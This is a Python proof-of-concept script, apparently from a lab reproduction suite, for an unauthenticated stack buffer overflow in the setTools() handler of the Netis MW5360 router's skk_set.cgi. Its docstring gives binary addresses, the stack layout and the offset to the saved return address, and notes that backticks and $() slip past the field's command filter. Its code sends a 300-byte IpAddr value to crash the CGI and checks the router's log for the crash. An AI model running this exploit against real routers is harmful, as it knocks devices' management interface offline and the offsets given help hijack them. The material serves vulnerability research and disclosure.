#!/usr/bin/env python3
"""VULN-mw5360-30 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
setTools() via sprintf of the `IpAddr` form value on the tools_set entry of
skk_set.cgi (CWE-121).

skk_set.cgi -> skk_set (0x419790) -> loop_set (0x4193b4) iterates the
CGI_SET_FUNC_MAP (0x43b2a0, 20-byte entries).  Entry 57 is
{"tools_set", 0x41458c (setTools), 0, 0, 0}.

setTools (0x41458c) opens a 0xc8-byte stack frame and reserves a **0x80-byte**
buffer at $fp+0x34 (memset(..., 0, 0x80) at 0x4145bc).  It reads:

    get_form_value(params, "tools_set")   0x4145fc -> atoi() must != 0
    get_form_value(params, "IpAddr")      0x41463c (string 0x427884)
    get_form_value(params, "type")        0x414654 (string 0x42788c) -> atoi()

then walks IpAddr checking only four bytes: 0x20 (space), 0x7c ('|'),
0x3b (';'), 0x26 ('&')  (0x41467c..0x414750).

For type==1 it does (0x414780, format 0x4278a4):

    sprintf($fp+0x34, "ping -c 4 -s 56 %s -W 1000 > %s &", IpAddr, "/tmp/result")

with NO length check: the destination is a 0x80-byte stack buffer and the
saved $ra sits 0x90 = 144 bytes above it ($fp+0xc4).  A 300-byte all-'a'
IpAddr (no shell metacharacter at all, so the 4-byte blacklist passes) makes
the formatted string ~340 bytes: it overwrites the local frame, the saved
$s0/$fp and the saved $ra (0x61616161) before `system(buf)` runs.  After
`system()` the function returns via `lw $ra, 0xc4($sp); jr $ra`
(0x414834 / 0x414844) -> SIGSEGV, caught by the binary's segv_handler, which
appends

    ./skk_set.cgi(segv_handler+0x40)[0x4071d0]

to /var/log/boa.log.  The CGI dies before printing ["SUCCESS"], so the
trigger response is HTTP 200 with an EMPTY body, the crash leaves
/tmp/lock_all.lock behind (the next skk_set.cgi request returns ["LOCK"]),
and boa itself stays alive.

This is a distinct memory-safety flaw from the shell command injection already
recorded for the same field (VULN-mw5360-01): that one needs shell
metacharacters (` ` `|` `;` `&` are filtered, backtick/$() are not); this one
triggers on a plain alphanumeric value and is fixed by bounding the sprintf,
not by fixing the shell escaping.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: tools_set=1 & type=1 & IpAddr=127.0.0.1 -> ["SUCCESS"] and adds
     no segv_handler entry to boa.log;
  4. trigger: tools_set=1 & type=1 & IpAddr=<300 x 'a'> does NOT return
     ["SUCCESS"] (HTTP 200 + empty body);
  5. trigger: boa.log gains a "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" line;
  6. post-crash state: the next skk_set.cgi request returns ["LOCK"];
  7. boa itself is still alive (GET /login.html -> 200).

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-30-stkof-settools-ipaddr.py --target http://127.0.0.1:56280
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-30-stkof-settools-ipaddr.py --target 127.0.0.1 --port 56280
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
OVE_N = 300


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def tools_post(base, ipaddr, timeout=10):
    params = {"tools_set": "1", "type": "1"}
    if ipaddr is not None:
        params["IpAddr"] = ipaddr
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauth context ---------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short IpAddr -> SUCCESS, no crash ----------------------
    st, body = tools_post(base, "127.0.0.1")
    checks.add("control: tools_set=1 & type=1 & IpAddr=127.0.0.1 -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short IpAddr adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. trigger: IpAddr = 300 x 'a' overflows the 0x80 sprintf buffer ---
    st, body = tools_post(base, "a" * OVE_N)
    checks.add("trigger: IpAddr=300 x 'a' does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body), f"HTTP {st} body={body[:80]!r}")

    # --- 5. trigger evidence ------------------------------------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2, f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 6. post-crash state: lock file left behind -------------------------
    st, body = tools_post(base, "127.0.0.1")
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 7. boa is still alive ----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi tools_set=1&type=1&IpAddr=<300 x 'a'> "
          "crashed netis.cgi in setTools (sprintf into 0x80 stack buffer at fp+0x34, $ra "
          "144 bytes above): HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> [\"LOCK\"]; control "
          f"IpAddr=127.0.0.1 -> [\"SUCCESS\"] and no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
